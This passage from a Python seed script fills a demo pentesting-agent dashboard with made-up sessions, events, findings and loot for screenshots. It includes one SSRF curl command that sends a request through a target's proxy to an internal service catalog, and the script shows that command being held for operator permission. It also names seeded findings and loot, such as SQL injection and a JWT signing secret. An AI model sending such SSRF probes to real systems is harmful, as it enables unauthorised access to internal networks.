               "reason": "internal destination via the target", "summary": "run_shell curl … 10.0.0.5:8500/v1/catalog/services",
               "category": "unknown-destination"}),
    ]:
        CLOCK.at(minute)
        autonomy.append_log(PID, entry)

    # ---- transcripts: publish every session's events through the real bus ----
    transcripts.start()
    events: list[tuple[float, int, dict]] = []
    order = 0

    def add(t_min, sess, body):
        nonlocal order
        order += 1
        ev = {**body, "session_id": sess.id, "ts": T0 + t_min * 60}
        events.append((ev["ts"], order, ev))

    for s in SESSIONS:
        span = max(0.5, s.end - s.start)
        add(s.start, s, {"kind": "spawned", "name": s.name, "role": s.role if s.kind == "agent" else (
            "setup" if s.kind == "setup" else None), "session_kind": s.kind,
            "parent_id": by_key[s.parent].id if s.parent else None, "handover": s.handover,
            "handover_refs": [], "model": s.model, "runtime": "openai", "provider_id": GATEWAY, "pentest_id": s.pid})
        add(s.start + 0.01, s, {"kind": "model", "model": s.model})
        add(s.start + 0.02, s, {"kind": "status", "state": "running"})
        steps = [st for st in s.steps if st.get("kind") != "data_marker"]
        n = max(1, len(steps))
        t_last = s.start
        for i, st in enumerate(steps):
            t = s.start + 0.05 + (span * 0.9) * (i / n)
            t_last = t
            if st["kind"] == "permission_request_marker":
                cmd = "curl -s 'https://api.acme.test/v1/media/proxy?url=http://10.0.0.5:8500/v1/catalog/services'"
                reason = "network destination could not be determined (URL passed through the target's proxy)"
                try:
                    from app import live_agents
                    fields = live_agents.permission_request_fields("req-ssrf-catalog", "run_shell",
                                                                   {"command": cmd, "shell": "bash"}, reason, "bash")
                except Exception:  # noqa: BLE001
                    fields = {"id": "req-ssrf-catalog", "request_id": "req-ssrf-catalog", "tool": "run_shell",
                              "input": {"command": cmd, "shell": "bash"}, "reason": reason, "rule": reason,
                              "rule_id": "scope-unknown-destination", "shell": "bash"}
                fields["created_at"] = T0 + t * 60
                add(t, s, {"kind": "permission_request", **fields})
                add(t + 0.01, s, {"kind": "status", "state": "waiting_user"})
                continue
            add(t, s, st)
        for minute, key, body in timeline:
            if key == s.key:
                add(minute, s, body)
        ui, uo, ucr, ucw = s.usage
        add(s.end - 0.05, s, {"kind": "usage", "context_tokens": s.ctx[0], "context_max": s.ctx[1], "in_tokens": ui,
                              "out_tokens": uo, "cache_read_tokens": ucr, "cache_write_tokens": ucw})
        end = s.end
        if s.final == "done":
            add(end, s, {"kind": "done", "summary": s.summary or "stage complete — results recorded"})
            add(end + 0.01, s, {"kind": "status", "state": "done", "end_reason": "completed"})
        elif s.final == "stopped":
            add(end, s, {"kind": "status", "state": "stopped", "end_reason": s.end_reason, "end_detail": s.end_detail})
        elif s.final == "paused":
            add(end, s, {"kind": "status", "state": "paused", "end_reason": "paused",
                         "end_detail": "paused by the operator"})
        elif s.final == "idle":
            add(end, s, {"kind": "status", "state": "idle"})
        # running / waiting_user: leave as is
    # data edges: every validator fed the reporter
    for k in ("val-sqli", "val-idor", "val-xss", "val-jwt"):
        add(149, by_key["reporter"], {"kind": "handoff", "from_id": by_key[k].id, "pentest_id": PID})

    events.sort(key=lambda e: (e[0], e[1]))
    for s in SESSIONS:
        transcripts.bind(s.id, s.pid, state._outputs_dir(state.PENTESTS[s.pid]))
    for ts, _o, ev in events:
        await state.bus.publish(ev)
        budget.REG.ingest(ev)
    await transcripts.flush()
    await asyncio.sleep(0.3)
    await transcripts.flush()

    # ---- usage doc: persisted by the registry, with a fixed start ----
    budget.REG.flush()
    for pid in (PID, DRAFT_PID):
        doc = db.get("usage", pid)
        if doc:
            doc["started_at"] = T0
            doc["last_activity"] = T0 + 158 * 60
            if pid == PID:
                doc["active_s"] = 152 * 60.0
            db.put("usage", pid, doc)

    # ---- facts the screenshot script needs ----
    live_states = {"running", "waiting_user", "idle"}
    meta = {
        "now": NOW, "pentest_id": PID, "draft_id": DRAFT_PID,
        "overseer_id": by_key["orch"].id,
        "workspace_session": by_key["val-ssrf"].id,
        "map_node": by_key["vr-img"].id, "map_node_name": by_key["vr-img"].name,
        "finding_id": fids["SQL injection in product search"],
        "loot_id": loot_ids["JWT HS256 signing secret"],
        "burn_rate_usd_per_min": 0.42,
        "live": [{"session_id": s.id, "name": s.name, "role": s.role if s.kind == "agent" else None,
                  "session_kind": s.kind, "parent_id": by_key[s.parent].id if s.parent else None,
                  "handover": s.handover, "handover_refs": [], "model": s.model, "runtime": "openai",
                  "provider_id": GATEWAY, "pentest_id": s.pid, "pending": []}
                 for s in SESSIONS if s.final in live_states],
        "running": sum(1 for s in SESSIONS if s.final in ("running", "waiting_user") and s.kind == "agent"),
    }
    (data_dir / "demo_meta.json").write_text(json.dumps(meta, indent=1), encoding="utf-8")
    print(f"[seed] {len(SESSIONS)} sessions, {len(events)} events, {len(fids)} findings, {len(loot_ids)} loot rows")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
